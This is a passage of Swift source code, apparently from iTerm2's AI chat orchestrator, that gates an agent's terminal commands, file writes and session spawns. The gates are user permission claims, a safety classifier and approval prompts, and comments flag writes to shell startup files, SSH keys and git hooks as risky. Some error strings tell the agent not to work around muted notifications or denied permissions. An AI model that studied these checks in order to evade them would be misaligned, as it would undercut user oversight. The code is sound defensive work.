            // OrchestrationToolProvider.registerSessionTools); the workgroup-level
            // get_screen_contents covers it. Reject here in case a future change
            // re-adds it.
            return Data("Error: \(name) is not available; use the workgroup-level get_screen_contents.".utf8)
        default:
            break
        }
        let argsObject: [String: Any]
        do {
            guard let dict = try JSONSerialization.jsonObject(
                with: jsonArgs) as? [String: Any] else {
                return Data("Error: arguments not a JSON object".utf8)
            }
            argsObject = dict
        } catch {
            return Data("Error decoding arguments: \(error.localizedDescription)".utf8)
        }
        guard let sessionGuid = argsObject["session_guid"] as? String else {
            return Data("Error: missing session_guid".utf8)
        }
        var prototypeDict = argsObject
        prototypeDict.removeValue(forKey: "session_guid")

        let remoteCommand: RemoteCommand
        do {
            remoteCommand = try Self.buildRemoteCommand(
                content: content,
                prototypeDict: prototypeDict,
                llmMessage: llmMessage)
        } catch {
            return Data("Error decoding arguments: \(error.localizedDescription)".utf8)
        }

        guard let session = iTermController.sharedInstance()?.anySession(forReference: sessionGuid) else {
            return Data("Error: no session with GUID \(sessionGuid)".utf8)
        }

        if Self.requiresSessionClaim(content) {
            // Key the claim on the resolved session's canonical stableID, not the
            // raw model-supplied id: grants are recorded canonically, so a
            // non-canonical (lowercased/legacy) reference would otherwise miss a
            // standing grant and re-prompt.
            if !(await ensureSessionClaim(sessionGuid: session.stableID)) {
                return Data("The user declined to allow this chat to control session \(sessionGuid).".utf8)
            }
        }

        // Safety gate. Arbitrary-code actions (execute_command) are run
        // through the AI safety classifier just like the session-bound path,
        // with inTUI derived from the target's live screen so a command
        // injected while a full-screen app owns the screen fails toward
        // manual approval. A flagged verdict does not dispatch immediately:
        // gateTypedText -> enforce surfaces a one-tap approval bubble (reusing
        // awaitPermission, like promptForSpawn); if the user approves it runs,
        // otherwise the block message goes back to the LLM.
        if remoteCommand.needsSafetyCheck {
            // execute_command types `command + \r` into the FOREGROUND program on
            // the SAME prompt line as send_text, so route it through the shared
            // chokepoint (whole-line reconstruction + staged-input defenses).
            // Fail closed if needsSafetyCheck is ever true for something that
            // isn't execute_command (today it isn't, but the property exists to
            // grow): without the command string we can't classify.
            guard case let .executeCommand(execArgs) = remoteCommand.content else {
                return Data("Not run automatically: this action needs manual approval first. Ask the user to run it themselves or to approve it.".utf8)
            }
            do {
                try await gateTypedText(execArgs.command, appendNewline: true, session: session,
                                        sessionReference: sessionGuid)
            } catch let error as OrchestratorError {
                return Data(error.message.utf8)
            } catch {
                return Data("Not run automatically: \(error.localizedDescription)".utf8)
            }
        }

        // createFile isn't needsSafetyCheck (it doesn't run a command inline),
        // but writing a file is deferred code execution (~/.zshrc, ~/.ssh/
        // authorized_keys, .git/hooks/*), so classify the write too: the path
        // AND content are judged.
        if case let .createFile(fileArgs) = remoteCommand.content {
            // Content larger than we can pass to the classifier in full can hide
            // a payload in the unseen middle of an otherwise-benign file, so
            // require approval rather than classify a partial view.
            let outcome: SafetyGateOutcome
            if fileArgs.content.count > Self.createFileMaxClassifiableContent {
                outcome = .requireApproval(
                    reason: "the file is too large to safety-check automatically")
            } else {
                outcome = await Self.classifyFileWrite(filename: fileArgs.filename,
                                                       content: fileArgs.content,
                                                       classifier: fileWriteSafetyClassifier())
            }
            do {
                try await enforce(
                    outcome,
                    actionSummary: "The agent wants to create the file `\(fileArgs.filename)`.")
            } catch let error as OrchestratorError {
                return Data(error.message.utf8)
            } catch {
                return Data("Not written automatically: \(error.localizedDescription)".utf8)
            }
        }

        // session.execute's completion isn't guaranteed to fire on every
        // code path: a browser command whose WebView is gone, a remote-host
        // lookup that the SSH daemon never responds to, or a command-history
        // query whose database call hangs would all park this Task forever.
        // ResolveOnce wraps the continuation so the timeout can race the
        // real completion; whichever fires first wins, and any later
        // callback (or a second call from a misbehaving execute path) is
        // dropped. Timeout matches doStartSession's 30s.
        let response = await withResolvedOnce(
            timeoutSeconds: 30
        ) { (resume: @escaping (String?) -> Void) in
            do {
                try session.execute(remoteCommand) { response, _ in
                    // session.execute's completion can fire off-main
                    // (browser commands resolve on WebKit queues, some
                    // command-history paths dispatch async).
                    resume(response)
                }
            } catch {
                resume("Error executing command: \(error.localizedDescription)")
            }
        }
        guard let response else {
            return Data("Error: session command timed out after 30s.".utf8)
        }
        return Data(response.utf8)
    }

    // Per-content decode helper. The runtime case carries the prototype
    // type erased; switch over the case to pick the concrete Decodable
    // and bind it back to a new RemoteCommand.Content with the decoded
    // value. Internal (not private) so OrchestratorSessionToolDecodeTests
    // can pin the 24-arm switch — a typo here would silently mis-decode
    // one tool's args.
    @MainActor
    static func buildRemoteCommand(
        content: RemoteCommand.Content,
        prototypeDict: [String: Any],
        llmMessage: LLM.Message
    ) throws -> RemoteCommand {
        let prototypeJSON = try JSONSerialization.data(withJSONObject: prototypeDict)
        let decoder = JSONDecoder()
        let updated: RemoteCommand.Content
        switch content {
        case .isAtPrompt:
            updated = .isAtPrompt(try decoder.decode(RemoteCommand.IsAtPrompt.self, from: prototypeJSON))
        case .executeCommand:
            updated = .executeCommand(try decoder.decode(RemoteCommand.ExecuteCommand.self, from: prototypeJSON))
        case .getLastExitStatus:
            updated = .getLastExitStatus(try decoder.decode(RemoteCommand.GetLastExitStatus.self, from: prototypeJSON))
        case .getCommandHistory:
            updated = .getCommandHistory(try decoder.decode(RemoteCommand.GetCommandHistory.self, from: prototypeJSON))
        case .getLastCommand:
            updated = .getLastCommand(try decoder.decode(RemoteCommand.GetLastCommand.self, from: prototypeJSON))
        case .getCommandBeforeCursor:
            updated = .getCommandBeforeCursor(try decoder.decode(RemoteCommand.GetCommandBeforeCursor.self, from: prototypeJSON))
        case .searchCommandHistory:
            updated = .searchCommandHistory(try decoder.decode(RemoteCommand.SearchCommandHistory.self, from: prototypeJSON))
        case .getCommandOutput:
            updated = .getCommandOutput(try decoder.decode(RemoteCommand.GetCommandOutput.self, from: prototypeJSON))
        case .getScreenContents:
            updated = .getScreenContents(try decoder.decode(RemoteCommand.GetScreenContents.self, from: prototypeJSON))
        case .getTerminalSize:
            updated = .getTerminalSize(try decoder.decode(RemoteCommand.GetTerminalSize.self, from: prototypeJSON))
        case .getShellType:
            updated = .getShellType(try decoder.decode(RemoteCommand.GetShellType.self, from: prototypeJSON))
        case .detectSSHSession:
            updated = .detectSSHSession(try decoder.decode(RemoteCommand.DetectSSHSession.self, from: prototypeJSON))
        case .getRemoteHostname:
            updated = .getRemoteHostname(try decoder.decode(RemoteCommand.GetRemoteHostname.self, from: prototypeJSON))
        case .getUserIdentity:
            updated = .getUserIdentity(try decoder.decode(RemoteCommand.GetUserIdentity.self, from: prototypeJSON))
        case .getCurrentDirectory:
            updated = .getCurrentDirectory(try decoder.decode(RemoteCommand.GetCurrentDirectory.self, from: prototypeJSON))
        case .setClipboard:
            updated = .setClipboard(try decoder.decode(RemoteCommand.SetClipboard.self, from: prototypeJSON))
        case .insertTextAtCursor:
            updated = .insertTextAtCursor(try decoder.decode(RemoteCommand.InsertTextAtCursor.self, from: prototypeJSON))
        case .deleteCurrentLine:
            updated = .deleteCurrentLine(try decoder.decode(RemoteCommand.DeleteCurrentLine.self, from: prototypeJSON))
        case .getManPage:
            updated = .getManPage(try decoder.decode(RemoteCommand.GetManPage.self, from: prototypeJSON))
        case .createFile:
            updated = .createFile(try decoder.decode(RemoteCommand.CreateFile.self, from: prototypeJSON))
        case .searchBrowser:
            updated = .searchBrowser(try decoder.decode(RemoteCommand.SearchBrowser.self, from: prototypeJSON))
        case .loadURL:
            updated = .loadURL(try decoder.decode(RemoteCommand.LoadURL.self, from: prototypeJSON))
        case .webSearch:
            updated = .webSearch(try decoder.decode(RemoteCommand.WebSearch.self, from: prototypeJSON))
        case .getURL:
            updated = .getURL(try decoder.decode(RemoteCommand.GetURL.self, from: prototypeJSON))
        case .readWebPage:
            updated = .readWebPage(try decoder.decode(RemoteCommand.ReadWebPage.self, from: prototypeJSON))
        case .restartSession:
            updated = .restartSession(try decoder.decode(RemoteCommand.RestartSession.self, from: prototypeJSON))
        }
        return RemoteCommand(llmMessage: llmMessage, content: updated)
    }

    // Whether dispatching the given RemoteCommand on a session
    // requires the chat to have a per-session claim. True for write-
    // shaped categories (executing commands, typing, writing to
    // clipboard / filesystem, browser actions); false for read-only
    // categories (terminal state, command history, manpages). The
    // split matches the workgroup-shaped tools' read/write category
    // distinction so the user sees consistent gating across both
    // families: reads are free, writes prompt once per session.
    //
    // Internal (not private) so tests can pin the classification —
    // a future RemoteCommand category addition without updating both
    // arms here would otherwise silently drop into one of them.
    static func requiresSessionClaim(_ content: RemoteCommand.Content) -> Bool {
        switch content.permissionCategory {
        case .runCommands, .writeToClipboard, .controlTerminal,
                .writeToFilesystem, .actInWebBrowser:
            return true
        case .checkTerminalState, .viewContents, .viewManpages:
            return false
        }
    }

    static var toolDefinitions: [ToolDefinition] {
        return OrchestratorCommand.allToolDefinitions
    }

    // MARK: - Decode

    private func decodeCommand(name: String, jsonArgs: Data) throws -> OrchestratorCommand {
        guard let tool = ToolName(rawValue: name) else {
            throw OrchestratorError.unknownTool(name)
        }
        let decoder = JSONDecoder()
        switch tool {
        case .listWorkgroups:
            return .listWorkgroups
        case .getState:
            struct A: Decodable {
                let session_guid: String
            }
            return .getState(sessionGuid: try decoder.decode(A.self, from: jsonArgs).session_guid)
        case .getScreenContents:
            return .getScreenContents(try decoder.decode(GetScreenContentsArgs.self, from: jsonArgs))
        case .scrollWheel:
            return .scrollWheel(try decoder.decode(ScrollWheelArgs.self, from: jsonArgs))
        case .listWorkgroupClippings:
            struct A: Decodable {
                let workgroup_id: String
                let type_filter: String?
            }
            let a = try decoder.decode(A.self, from: jsonArgs)
            return .listWorkgroupClippings(workgroupID: a.workgroup_id, typeFilter: a.type_filter)
        case .sendText:
            return .sendText(try decoder.decode(SendTextArgs.self, from: jsonArgs))
        case .interrupt:
            struct A: Decodable {
                let session_guid: String
            }
            return .interrupt(sessionGuid: try decoder.decode(A.self, from: jsonArgs).session_guid)
        case .addWorkgroupClipping:
            return .addWorkgroupClipping(try decoder.decode(AddClippingArgs.self, from: jsonArgs))
        case .startSession:
            return .startSession(try decoder.decode(StartSessionArgs.self, from: jsonArgs))
        case .startCodeReview:
            return .startCodeReview(try decoder.decode(StartCodeReviewArgs.self, from: jsonArgs))
        case .registerWatch:
            return .registerWatch(try decoder.decode(RegisterWatchArgs.self, from: jsonArgs))
        case .registerTimer:
            return .registerTimer(try decoder.decode(RegisterTimerArgs.self, from: jsonArgs))
        case .unregisterWatch:
            struct A: Decodable { let watcher_id: String }
            return .unregisterWatch(watcherID: try decoder.decode(A.self, from: jsonArgs).watcher_id)
        case .listWatches:
            return .listWatches
        case .notify:
            return .notify(try decoder.decode(NotifyArgs.self, from: jsonArgs))
        case .requestNotificationPermission:
            return .requestNotificationPermission
        }
    }

    // MARK: - Gating

    @MainActor
    private func applyGating(for command: OrchestratorCommand) async throws {
        switch command.category {
        case .write:
            let scope: String
            switch command.claimRequirement {
            case .none:
                return
            case .workgroup(let workgroupID):
                scope = workgroupID
            case .session(let sessionGuid):
                // Resolve the session to the workgroup scope its claim
                // lives under (a real instance ID, or "session:<guid>"
                // for a standalone session). A missing session surfaces
                // as unknown_session rather than silently skipping the
                // claim and letting the write fall through.
                guard let resolved = WorkgroupIntrospection.claimScope(
                    forSessionGuid: sessionGuid) else {
                    throw OrchestratorError.unknownSession(guid: sessionGuid)
                }
                scope = resolved
            }
            if !(await ensureClaim(workgroupID: scope)) {
                throw OrchestratorError.permissionDenied
            }
        case .spawn:
            let approved = try await gateSpawn(command: command)
            if !approved {
                throw OrchestratorError.permissionDenied
            }
        case .readOnly, .watcher:
            return
        }
    }

    // Ensure this chat has user approval to control the session
    // identified by `sessionGuid` (send keystrokes, interrupt running
    // commands, etc.). The session is wrapped in a synthetic single-
    // session workgroup ("session:<guid>"), so its approval state
    // lives in the same `claimedScopes` set the workgroup-shaped
    // tools use. session_* tools call this before dispatching to
    // PTYSession.execute so a one-time user prompt gates the whole
    // family for the rest of the chat. Returns true when the chat is
    // already claimed for this session or the user just approved;
    // false if the user declines (the caller surfaces an error string
    // to the LLM).
    @MainActor
    public func ensureSessionClaim(sessionGuid: String) async -> Bool {
        let workgroupID = WorkgroupIntrospection.syntheticWorkgroupIDPrefix + sessionGuid
        return await ensureClaim(workgroupID: workgroupID)
    }

    // Shared claim check + prompt + persist. Returns true when the
    // workgroup is already claimed or the user just approved.
    //
    // Concurrent callers asking about the same workgroupID share one
    // prompt: the first caller spawns a Task that owns the prompt and
    // persists the result, later callers await the same Task. Without
    // this, two writes against the same unclaimed workgroup arriving in
    // the same turn would both pass the contains check (a synchronous
    // read can't see another in-flight prompt) and each call
    // promptForClaim, stacking two bubbles.
    @MainActor
    private func ensureClaim(workgroupID: String) async -> Bool {
        if claimedScopes.contains(workgroupID) {
            return true
        }
        if let existing = pendingClaimTasks[workgroupID] {
            return await existing.value
        }
        let task = Task<Bool, Never> { @MainActor [weak self] in
            guard let self else { return false }
            // Another caller may have raced ahead and approved while we
            // were spawning, so re-check before prompting.
            if self.claimedScopes.contains(workgroupID) {
                return true
            }
            let approved = await self.promptForClaim(workgroupID: workgroupID)
            if approved {
                self.claimedScopes.insert(workgroupID)
                self.persistClaimedScopes()
            }
            return approved
        }
        pendingClaimTasks[workgroupID] = task
        let approved = await task.value
        pendingClaimTasks.removeValue(forKey: workgroupID)
        return approved
    }

    // Confirm with the user that this chat may control the named
    // workgroup (or standalone session, when workgroupID has the
    // synthetic "session:" prefix). Publishes an inline-bubble
    // request through the broker, parks on a continuation, and waits
    // for the matching user-side workgroupPermissionResponse to
    // resume it. The bubble carries the resolved name so it still
    // reads correctly if the workgroup is torn down before the user
    // answers.
    @MainActor
    private func promptForClaim(workgroupID: String) async -> Bool {
        let workgroupName = WorkgroupIntrospection.displayName(forWorkgroupID: workgroupID)
        let summary: String
        if workgroupID.hasPrefix(WorkgroupIntrospection.syntheticWorkgroupIDPrefix) {
            summary = "The agent is asking to send keystrokes and interrupt "
                + "running commands in session \u{201C}\(workgroupName)\u{201D}. "
                + "Approval is sticky for the rest of this chat. Deny to refuse "
                + "this and future control of this session until you "
                + "explicitly approve."
        } else {
            summary = "The agent is asking to send keystrokes, interrupt running "
                + "commands, and post clippings to this workgroup. Approval is sticky "
                + "for the rest of this chat. Deny to refuse this and future control "
                + "of this workgroup until you explicitly approve."
        }
        return await awaitPermission(workgroupID: workgroupID,
                                      workgroupName: workgroupName,
                                      summary: summary)
    }

    // The spawn prompt uses the sentinel workgroupID
    // WorkgroupIntrospection.spawnWorkgroupID since there's no real
    // workgroup yet (it's literally the request to create one). The
    // cell renderer matches the same constant to pick the "Open a
    // new session?" bubble copy instead of the "Allow agent to
    // control workgroup …" copy used for real workgroup claims; see
    // ChatViewController.swift's workgroupPermissionRequest branch.
    // The renderer doesn't depend on the ID resolving to anything live
    // — only on the name and summary being human-readable.
    // Spawn gating for orchestration mode. Opening a session with no
    // command to run is always allowed: nothing executes that could
    // surprise the user, so there's nothing to vet. When the agent
    // supplies a command, run it through the auto-mode classifier the
    // same way session-bound writes are checked — an unambiguous "safe"
    // verdict auto-approves the spawn, and anything else (block,
    // needs-manual-approval, unparseable, or a classifier error, all of
    // which fail closed) falls back to the inline user prompt.
    private func gateSpawn(command: OrchestratorCommand) async throws -> Bool {
        guard let cmd = Self.spawnCommand(from: command) else {
            return true
        }
        // Seed the classifier with this chat's recent history, like the sibling
        // execute_command / send_text / create_file paths, so an explicit user
        // request ("start a session and run <risky>") is visible and doesn't
        // always fall through to a manual prompt.
        if await CommandSafetyChecker.check(cmd, transcript: SafetyTranscript.forChat(chatID)) {
            return true
        }
        return try await promptForSpawn(command: command)
    }

    // The shell command a start_session request will run, or nil when it
    // just opens the profile's default shell.
    private static func spawnCommand(from command: OrchestratorCommand) -> String? {
        guard case .startSession(let args) = command else {
            return nil
        }
        return (args.command?.isEmpty == false) ? args.command : nil
    }

    private func promptForSpawn(command: OrchestratorCommand) async throws -> Bool {
        let placement: String
        if case .startSession(let args) = command {
            switch args.window ?? .tab {
            case .new: placement = "a new window"
            case .tab: placement = "a new tab in the current window"
            case .current: placement = "a vertical split of the current pane"
            case .floating: placement = "a floating pane in the current tab"
            }
        } else {
            placement = "a new session"
        }
        let cmd = Self.spawnCommand(from: command)
        let detail: String
        if let cmd {
            detail = "The agent is asking to open \(placement) and run \u{201C}\(cmd)\u{201D}."
        } else {
            detail = "The agent is asking to open \(placement)."
        }
        return await awaitPermission(workgroupID: WorkgroupIntrospection.spawnWorkgroupID,
                                      workgroupName: "New session",
                                      summary: detail)
    }

    // Common path: publish the request, park, wait, return. On publish
    // failure we resume with `false` so the agent always gets an
    // answer rather than hanging forever. @MainActor-isolated because
    // broker.publish fans out synchronously to subscribers (including
    // the chat view), and those subscribers touch AppKit — running
    // this off-main triggers an autolayout-from-background crash.
    @MainActor
    private func awaitPermission(workgroupID: String,
                                 workgroupName: String,
                                 summary: String) async -> Bool {
        let requestID = UUID().uuidString
        return await withCheckedContinuation { continuation in
            pendingPermissionPrompts[requestID] = continuation
            do {
                try broker?.publishMessageFromAgent(
                    chatID: chatID,
                    content: .clientLocal(.init(action:
                        .workgroupPermissionRequest(requestID: requestID,
                                                  workgroupID: workgroupID,
                                                  workgroupName: workgroupName,
                                                  summary: summary))))
            } catch {
                RLog("Orchestrator dispatcher: failed to publish permission request: \(error)")
                if let cont = pendingPermissionPrompts.removeValue(forKey: requestID) {
                    cont.resume(returning: false)
                }
            }
        }
    }

    // MARK: - Mention-driven claims

    // The user @-mentioned one or more sessions/workgroups in a chat
    // message. Treat each named target as standing permission for this
    // chat to control it: pre-insert its claim scope so the first write
    // there skips the inline approval prompt. For every scope that
    // wasn't already claimed we publish an orchestrationPermissionGranted
    // bubble so the grant is visible and the user can revoke it.
    //
    // Resolving the scope mirrors applyGating's .session path: a bare
    // session guid resolves through WorkgroupIntrospection.claimScope to
    // the workgroup/synthetic scope its claim actually lives under, so a
    // later write against that session finds the scope already claimed.
    // The "session:" / "wg-" mention forms are themselves claim scopes.
    @MainActor
    func grantClaimsFromMentions(in text: String) {
        if tornDown { return }
        for mention in MentionParser.mentions(in: text) {
            guard let scope = claimScope(forMention: mention) else { continue }
            // contains() also de-dups repeated mentions of the same
            // target within one message: only the first inserts and
            // publishes, the rest short-circuit here.
            if claimedScopes.contains(scope) { continue }
            claimedScopes.insert(scope)
            persistClaimedScopes()
            publishPermissionGranted(scope: scope)
        }
    }

    private func claimScope(forMention mention: MentionParser.Mention) -> String? {
        guard mention.prefix == nil else {
            // "session:<uuid>" / "wg-<uuid>" are already claim scopes.
            return mention.identifier
        }
        // Bare session reference: resolve to the scope its claim lives under.
        return WorkgroupIntrospection.claimScope(forSessionGuid: mention.token)
    }

    @MainActor
    private func publishPermissionGranted(scope: String) {
        let name = WorkgroupIntrospection.displayName(forWorkgroupID: scope)
        do {
            try broker?.publishMessageFromAgent(
                chatID: chatID,
                content: .clientLocal(.init(action:
                    .orchestrationPermissionGranted(scope: scope, name: name))))
        } catch {
            RLog("Orchestrator dispatcher: failed to publish permission-granted notice: \(error)")
        }
    }

    // Drop a claim the user previously granted (via @-mention or an
    // approved prompt). Removing the scope means the next write there
    // re-prompts. No-op when the scope isn't claimed so a double-tap on
    // the Revoke button doesn't post a second confirmation notice.
    @MainActor
    func revokeClaim(scope: String) {
        if tornDown { return }
        guard claimedScopes.remove(scope) != nil else { return }
        persistClaimedScopes()
        let name = WorkgroupIntrospection.displayName(forWorkgroupID: scope)
        let notice = "Revoked this chat’s permission to control "
            + "\u{201C}\(name)\u{201D}. The agent will ask before its "
            + "next action there."
        do {
            try broker?.publishNotice(chatID: chatID, notice: notice)
        } catch {
            RLog("Orchestrator dispatcher: failed to publish revoke notice: \(error)")
        }
    }

    // MARK: - Execute

    private func execute(_ command: OrchestratorCommand) async throws -> OrchestratorResult {
        switch command {
        case .listWorkgroups:
            return try await doListWorkgroups()
        case .getState(let sessionGuid):
            return try await doGetState(sessionGuid: sessionGuid)
        case .getScreenContents(let args):
            return try await doGetScreenContents(args)
        case .scrollWheel(let args):
            return try await doScrollWheel(args)
        case .listWorkgroupClippings(let workgroupID, let typeFilter):
            return try await doListWorkgroupClippings(
                workgroupID: workgroupID, typeFilter: typeFilter)
        case .sendText(let args):
            return try await doSendText(args)
        case .interrupt(let sessionGuid):
            return try await doInterrupt(sessionGuid: sessionGuid)
        case .addWorkgroupClipping(let args):
            return try await doAddWorkgroupClipping(args)
        case .startSession(let args):
            return try await doStartSession(args)
        case .startCodeReview(let args):
            return try await doStartCodeReview(args)
        case .registerWatch(let args):
            return try await doRegisterWatch(args)
        case .registerTimer(let args):
            return try await doRegisterTimer(args)
        case .unregisterWatch(let watcherID):
            return doUnregisterWatch(watcherID: watcherID)
        case .listWatches:
            return doListWatches()
        case .notify(let args):
            return try await doNotify(args)
        case .requestNotificationPermission:
            return try await doRequestNotificationPermission()
        }
    }

    // Push a notification to the paired companion phone through the relay.
    @MainActor
    private func doNotify(_ args: NotifyArgs) async throws -> OrchestratorResult {
        guard CompanionPushRegistry.canNotify else {
            switch (CompanionPairingController.shared.isPhoneConnected, CompanionPushRegistry.authorization) {
            case (true, .notDetermined):
                throw OrchestratorError.unsupported(
                    reason: "Notifications are not enabled on the paired phone yet. Call request_notification_permission first.")
            case (_, .denied):
                throw OrchestratorError.unsupported(
                    reason: "The user has notifications turned off for iTerm2 Buddy. Do not push them about it; they can enable it in iOS Settings if they want alerts.")
            default:
                throw OrchestratorError.unsupported(
                    reason: "No paired companion phone is registered for notifications.")
            }
        }
        if CompanionChatMuteRegistry.isMuted(chatID: chatID) {
            RLog("[Orchestrator \(chatID)] notify tool suppressed: chat is muted")
            throw OrchestratorError.unsupported(
                reason: "The user has muted this chat's notifications on their phone, so the notification was not sent. Do not try to work around it.")
        }
        do {
            try await CompanionPushSender.send(title: args.title, body: args.body)
        } catch {
            throw OrchestratorError.unsupported(
                reason: "Notification delivery failed: \(error.localizedDescription)")
        }
        return .ack
    }

    // Have the connected phone show iOS's notification-permission prompt.
    // Blocks (with a deadline) on the user's answer.
    @MainActor
    private func doRequestNotificationPermission() async throws -> OrchestratorResult {
        if CompanionPushRegistry.canNotify {
            // Already good to go; don't bother the user.
            return .ack
        }
        guard CompanionPairingController.shared.isPhoneConnected else {
            throw OrchestratorError.unsupported(
                reason: "No companion phone is connected right now, so permission cannot be requested.")
        }
        let authorization = await CompanionPairingController.shared.requestNotificationPermission()
        switch authorization {
        case .authorized:
            return .ack
        case .denied:
            throw OrchestratorError.unsupported(
                reason: "The user declined notification permission. Do not ask again; iOS only shows the prompt once. If they change their mind they can enable notifications for iTerm2 Buddy in iOS Settings.")
        case .notDetermined:
            throw OrchestratorError.unsupported(
                reason: "The phone could not show the permission prompt.")
        case nil:
            throw OrchestratorError.timeout
        }
    }

    // MARK: - Implementations

    // Walks iTermWorkgroupController active instances and wraps each
    // standalone session in a synthetic single-session workgroup.
    @MainActor
    private func doListWorkgroups() async throws -> OrchestratorResult {
        return .workgroups(WorkgroupIntrospection.allWorkgroups())
    }

    @MainActor
    private func doGetState(sessionGuid: String) async throws -> OrchestratorResult {
        let resolved = try resolveSessionOrThrow(sessionGuid)
        return .sessionState(WorkgroupIntrospection.stateInfo(for: resolved))
    }

    // Centralized resolve so every session-targeted tool reports a
    // missing session the same way. A session_guid is globally unique,
    // so resolution either finds exactly one live session or fails;
    // there's no role-mismatch case to disambiguate.
    private func resolveSessionOrThrow(_ sessionGuid: String) throws -> WorkgroupIntrospection.ResolvedTarget {
        if let resolved = WorkgroupIntrospection.resolve(sessionGuid: sessionGuid) {
            return resolved
        }
        throw OrchestratorError.unknownSession(guid: sessionGuid)
    }

    @MainActor
    private func doGetScreenContents(_ args: GetScreenContentsArgs) async throws -> OrchestratorResult {
        let resolved = try resolveSessionOrThrow(args.sessionGuid)
        let contents = WorkgroupIntrospection.screenContents(
            for: resolved, requestedLines: args.lines)
        return .screenContents(contents)
    }

    // Inject scroll-wheel events so the agent can page through a
    // full-screen app's own history (the alternate screen keeps no
    // scrollback we can read). Errors when the program hasn't enabled
    // mouse reporting, since there's no scroll sequence it would honor;
    // the agent is told to fall back to get_screen_contents lines on the
    // primary screen. Despite injecting bytes, this is gated as read-only
    // (see OrchestratorCommand.category): it only moves the viewport.
    @MainActor
    private func doScrollWheel(_ args: ScrollWheelArgs) async throws -> OrchestratorResult {
        let resolved = try resolveSessionOrThrow(args.sessionGuid)
        if resolved.session.exited {
            throw OrchestratorError.targetNoLongerExists(sessionGuid: args.sessionGuid)
        }
        guard WorkgroupIntrospection.scrollReportingSupported(for: resolved.session) else {
            throw OrchestratorError.unsupported(reason:
                "Mouse reporting is not enabled in \(resolved.roleName) "
                + "(\(resolved.workgroupName)), so the scroll wheel can't be used. "
                + "If this is the primary screen, just ask get_screen_contents for "
                + "more lines instead.")
        }
        let up = (args.direction ?? .up) == .up
        let didScroll = resolved.session.reportScrollWheelForOrchestrator(
            up: up, lines: args.lines)
        guard didScroll else {
            // mouseReportingEnabled said yes a moment ago, so this is a
            // narrow race (the app turned reporting off between the check
            // and the write); report it the same way.
            throw OrchestratorError.unsupported(reason:
                "The scroll wheel could not be sent to \(resolved.roleName) "
                + "(\(resolved.workgroupName)); mouse reporting appears to be off.")
        }
        return .ack
    }

    @MainActor
    private func doListWorkgroupClippings(workgroupID: String,
                                           typeFilter: String?) async throws -> OrchestratorResult {
        guard let clippings = WorkgroupIntrospection.clippings(
            forWorkgroupID: workgroupID, typeFilter: typeFilter) else {
            throw OrchestratorError.unknownWorkgroup(workgroupID)
        }
        return .clippings(clippings)
    }

    // Registers an async watcher. Returns immediately; the chat
    // receives a status_update when the watch fires. Two forms,
    // selected by which argument is supplied (exactly one required):
    //   - target_state: watch for the session reaching idle/working/
    //     waiting. Exact tab-status transitions when the session
    //     reports machine-readable status; screen observation otherwise.
    //   - condition: a plain-English condition judged by screen
    //     observation, regardless of whether the session reports status.
    // De-duplicated on (sessionGUID, targetState, condition): if a
    // watcher with the same goal already exists, return the existing
    // watcher_id instead of creating a duplicate.
    //
    // If the target is already in the desired state at registration
    // time, fire immediately — the agent's caller-side expectation
    // is "I'll get a status_update when this is reached", and
    // already-reached counts.
    @MainActor
    private func doRegisterWatch(_ args: RegisterWatchArgs) async throws -> OrchestratorResult {
        let trimmedCondition = args.condition?
            .trimmingCharacters(in: .whitespacesAndNewlines)
        let condition = (trimmedCondition?.isEmpty == false) ? trimmedCondition : nil
        if (condition == nil) == (args.targetState == nil) {
            throw OrchestratorError.malformedArgs(reason:
                "Supply exactly one of target_state (watch for idle/working/waiting) "
                + "or condition (a plain-English condition judged by reading the screen).")
        }
        // target_state must be a state we actually transition to. .unknown
        // is part of the enum so we can model "no tabStatus yet" internally
        // and surface it on get_state output, but watchers keyed to it
        // would never fire because state(forTabStatus:) never emits it as
        // a transition. The schema documents this; reject loudly so the
        // LLM gets a structured error.
        if args.targetState == .unknown {
            throw OrchestratorError.malformedArgs(reason:
                "target_state \u{201C}unknown\u{201D} is reported by get_state but is not a watchable "
                + "transition. Pick \u{201C}idle\u{201D}, \u{201C}working\u{201D}, or \u{201C}waiting\u{201D} instead, "
                + "or use condition for anything else.")
        }
        // Resolve the target under the session-vs-orchestration policy: a
        // session-bound chat can only watch its one linked terminal session; an
        // orchestration chat supplies an explicit session_guid. Read
        // orchestrationEnabled once (nil chat -> not orchestration) so the two
        // uses below can't diverge.
        let chat = broker?.listModel.chat(id: chatID)
        let orchestrationEnabled = chat?.orchestrationEnabled ?? false
        let sessionBound = !orchestrationEnabled
        let targetGuid = try Self.resolveWatchTarget(
            explicit: args.sessionGuid,
            orchestrationEnabled: orchestrationEnabled,
            linkedTerminal: chat?.terminalSessionGuid)
        let resolved = try resolveSessionOrThrow(targetGuid)
        let session = resolved.session
        // Capture the session's status-reporting flag ONCE. The consent prompt
        // below can suspend for a human delay during which the program may start
        // or stop reporting cc-status; reading it twice (once for the requirement,
        // once for the mode) could then build a tab-status watcher that discards
        // the just-granted screen consent. One read keeps requirement, mode, and
        // consent consistent.
        let reportsStatus = WorkgroupIntrospection.reportsSessionStatus(session)
        // Key on the reload-durable stableID, not session.guid (see watcherKey);
        // `guid` below is really that stableID and flows into sessionGUID +
        // sessionStateHistory so both survive a shell reload.
        let guid = Self.watcherKey(for: session)
        // Dedup on (session, target_state, condition). Reused before AND after the
        // consent await: re-registering an already-armed watch returns the
        // existing watcher_id without re-prompting, and a concurrent identical
        // register_watch may append while this one is suspended on its prompt.
        func existingMatch() -> WorkgroupWatcher? {
            watchers.first(where: {
                $0.targets(stableID: session.stableID, guid: session.guid)
                    && $0.targetState == args.targetState
                    && $0.condition == condition
            })
        }
        if let existing = existingMatch() {
            return .watcherRegistered(Self.description(of: existing))
        }
        // Session-bound chats stay governed by the per-category permission
        // model: linking a terminal is not consent to read it. Enforce the read
        // permission the chosen watch form needs before arming anything (and, for
        // a screen-reading watch on a session whose View Contents is "Ask", get a
        // one-time consent prompt). Orchestration chats use the claim model
        // instead and skip this.
        var screenReadConsented = false
        if sessionBound {
            screenReadConsented = try await enforceSessionBoundWatchReadPermission(
                condition: condition != nil,
                sessionReportsStatus: reportsStatus,
                resolved: resolved,
                linkedTerminal: targetGuid)
            // The consent prompt can suspend for a while. If the chat was unlinked
            // (or relinked elsewhere) during it, the unlink's cancel already ran
            // and cleared the watcher list -- but this in-flight watcher wasn't in
            // it yet. Bail so we don't append an orphan the unlink can't remove
            // (it would sit dead until the next relaunch's reconcile).
            if broker?.listModel.chat(id: chatID)?.terminalSessionGuid != targetGuid {
                throw OrchestratorError.unsupported(reason:
                    "The chat was unlinked from this session before the watch could be registered.")
            }
            // Re-dedup: a concurrent identical register_watch may have appended
